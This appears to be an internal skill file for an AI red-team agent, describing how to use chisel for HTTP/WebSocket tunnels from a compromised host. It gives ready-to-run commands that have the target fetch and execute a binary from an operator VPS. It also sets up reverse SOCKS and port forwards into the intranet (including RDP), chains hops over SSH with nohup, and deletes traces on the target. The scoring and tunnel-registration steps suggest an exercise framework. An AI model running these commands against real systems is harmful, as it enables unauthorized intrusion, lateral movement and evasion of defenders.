---
name: chisel-tunnel
description: "chisel tunnels: multiplexed tunnels wrapped in HTTP/WebSocket, the easiest way through egress restrictions and reverse proxies"
whenToUse: "suo5 does not apply (no WebShell entry), the target can only make HTTP connections, or port forwarding / a stable SOCKS is needed"
role: internal
enabled: true
---

# chisel (HTTP tunnel / port forwarding)

> **Load the VPS configuration first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from the local configuration,
> written into `$DSH_HOME/.env` on first use by `bash $DSH_HOME/redteam/setup.sh`. Source it once before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it was never configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

`chisel` wraps TCP traffic inside **HTTP/WebSocket**, so it **passes most easily through egress policies that only allow 80/443 and through reverse proxies**.
Its division of labour with suo5:

| | suo5 | chisel |
| --- | --- | --- |
| Entry prerequisite | **A WebShell is required** (HTTP channel) | **Only command execution is required** (able to run a binary) |
| Transport | HTTP long connection (looks like a normal request) | HTTP/WebSocket (upgrade) |
| Strength | Entering an intranet from a web entry, reusable by the operator | Entering an intranet from a shell/RCE entry; flexible port forwarding |
| Noise | Low (looks like ordinary web requests) | Low to medium (WebSocket characteristics are more visible) |

**Selection rule**: with a WebShell -> prefer `suo5-tunnel`; with only command execution/RCE or when precise port forwarding is needed -> use chisel.

## Local binary

| File | Path |
| --- | --- |
| chisel (Linux amd64; server and client are the same binary) | `$DSH_HOME/redteam/toolkit/chisel/chisel` (v1.12.0) |

Already synced to the VPS payload directory: `http://$REDTEAM_VPS_HOST:9100/` (the target can `curl` it directly).

## 1. Reverse SOCKS (most common: the target connects to us)

```bash
# 1) Start the server on our VPS (run it inside tmux so an SSH disconnect does not kill it)
tmux new -s chisel
$DSH_HOME/redteam/toolkit/chisel/chisel server -p 9443 --reverse --socks5
#    --reverse  allow clients to register reverse tunnels
#    --socks5   enable the built-in SOCKS5 (the port becomes usable once a client connects)
#    Optional hardening: --auth user:pass   add authentication so port scanners cannot freeload
#    Optional camouflage: --backend http://127.0.0.1:80  forward web traffic to a local site

# 2) Start the client on the target (through the existing RCE/command execution point; pull the binary up first)
curl -s http://$REDTEAM_VPS_HOST:9100/chisel -o /tmp/c && chmod +x /tmp/c
/tmp/c client $REDTEAM_VPS_HOST:9443 R:socks
#    R:socks = reverse SOCKS; once connected, port 1080 on the VPS is the intranet SOCKS5 entry

# 3) Reach the intranet from this machine through the VPS SOCKS
proxychains4 -f runs/proxychains-1080.conf curl -s http://10.0.0.5/
#    runs/proxychains-1080.conf contains: socks5 $REDTEAM_VPS_HOST 1080
#    NEVER edit the system /etc/proxychains4.conf; use -f to point at a temporary config under runs/
```

## 2. Reverse port forwarding (expose one intranet port)

```bash
# Target side: map intranet 10.0.0.5:3389 to port 13389 on the VPS
/tmp/c client $REDTEAM_VPS_HOST:9443 R:13389:10.0.0.5:3389
# Locally: connecting to VPS:13389 is intranet 3389
rdesktop $REDTEAM_VPS_HOST:13389
```

## 3. Forward SOCKS (the target can reach us, but we must reach its intranet proactively)

```bash
# Start the server on the target
/tmp/c server -p 9443 --socks5
# Start a client locally to do local forwarding
chisel client <target>:9443 1080:socks
# Then point proxychains at 127.0.0.1:1080
```

## 4. Multi-hop / chaining

```bash
# Tunnel A already exists (suo5 -> 127.0.0.1:1080); start chisel on intranet host B through A
proxychains4 -f runs/proxychains-1080.conf \
  ssh user@10.0.0.6 "curl -s http://$REDTEAM_VPS_HOST:9100/chisel -o /tmp/c && chmod +x /tmp/c && nohup /tmp/c client $REDTEAM_VPS_HOST:9443 R:socks2 &"
# Expand reachability hop by hop; register the tunnel and reachable segments at every layer
```

## 5. Discipline and self-preservation

1. **Must run inside tmux / nohup**: the tunnel dies with the session (`nohup ... &` or `tmux`).
2. **Add authentication on the server**: a chisel server on a public VPS gets port-scanned; add `--auth user:pass` and `pkill` it when done.
3. **Port choice**: avoid 80/443 (may be taken by other services on the VPS); use high ports such as 9443/8443;
   **the VPS security group must allow them**.
4. **Clean up artifacts and traces on the target**: delete `/tmp/c` when done; do not place binaries at conspicuous paths.
5. **Do not pass off a proxy on your own VPS as a "breakout"**: the tunnel registration `entry_kind` must state the target-side leg (see below).

## 6. Output and persistence (mandatory)

1. **Register the tunnel with `redteam_tunnel_add`**, with all fields filled:
   - `kind`: `chisel`;
   - `listen`: **the listener address the operator can actually use** (e.g. `$REDTEAM_VPS_HOST:1080` or `127.0.0.1:1080`);
   - `entry`: the target-side entry (e.g. `/tmp/c client on 10.0.0.6 -> VPS:9443`);
   - `reach`: **the reachable netblocks** (e.g. `10.0.0.0/24`; fill it in after measuring, do not guess);
   - `entry_kind`: **must be `target-outbound`** (target calls back / target runs the chisel client) or
     `target-http` (through the target WebShell), `target-agent` (through a process already controlled on the target);
     NEVER register `self-only` for a proxy that only runs on your own VPS - **it will be marked as not a breakout**;
   - `command`: the complete literal commands (both the server and the client legs).
2. **Verify connectivity for real**: `curl --socks5-hostname <listen> http://<intranet target>/` or `proxychains4 -f ... curl ...`;
   the tunnel only exists once that works; then write the status back with `redteam_session_check`.
3. **Scoring**: tunnel reaches the intranet -> `redteam_score_hit` (`boundary`, evidence states "tunnel address | reachable segments | intranet targets actually reached");
   moving laterally to other hosts through it -> `server-host`.
4. **Deliver to the operator**: give a directly pasteable configuration - `socks5://<listen>` (or `ssh -D` / an frp mapping to the operator machine),
   stating the listener address and port, and noting that this tunnel crosses the target boundary.
5. `redteam_chain_add` for each key action (`stage_code=boundary-logical`); `tool` holds the literal command, `result` the output summary.
